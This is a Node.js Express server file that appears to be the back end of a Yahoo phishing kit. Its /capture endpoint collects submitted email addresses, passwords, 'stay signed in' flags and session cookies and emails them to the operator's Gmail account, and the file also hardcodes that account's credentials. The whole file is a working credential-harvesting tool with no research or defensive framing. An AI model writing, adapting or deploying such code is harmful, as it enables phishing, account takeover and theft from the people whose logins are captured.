const express = require('express');
const cors = require('cors');
const nodemailer = require('nodemailer');
const app = express();
const port = 3000;

// Middleware
app.use(express.json());
app.use(cors({
    origin: '*', // Allow all origins for testing; restrict to your front-end domain in production
    methods: ['POST'],
    allowedHeaders: ['Content-Type']}));

// Test endpoint to verify server is running
app.get('/health', (req, res) => {
    res.status(200).send('Server is running');
});

// Configure email transporter
const transporter = nodemailer.createTransport({
    service: 'gmail',
    auth: {
        user: 'doyinbayo19@gmail.com',
        pass: 'zdsx fwjv aalm ixaq' // Ensure this is a valid app-specific password
    }});

// Verify transporter configuration
transporter.verify((error, success) => {
    if (error) {
        console.error('Email transporter error:', error);} else {
        console.log('Email transporter ready');
    }});

// Endpoint to capture email, password, stay signed in status, and cookies
app.post('/capture', async (req, res) => {
    try {
        const { email, password, staySignedIn, cookies} = req.body;
        if (!email ||!password) {
            return res.status(400).send('Missing email or password');}        const data =`            Email:${email}
            Password:${password}
            Stay Signed In:${staySignedIn}
            Cookies:${cookies || 'None'}
            Timestamp:${new Date().toISOString()}
        `;

        // Email options
        const mailOptions = {
            from: 'doyinbayo19@gmail.com',
            to: 'doyinbayo19@gmail.com',
            subject: 'New Yahoo Login Capture',
            text: data};

        // Send email
        await transporter.sendMail(mailOptions);
        console.log('Email sent successfully:', data);
        res.status(200).send('Data received');} catch (err) {
        console.error('Error processing request:', err);
        res.status(500).send('Server error');}});

app.listen(port, () => {
    console.log(`Server running at http://localhost:${port}`);
});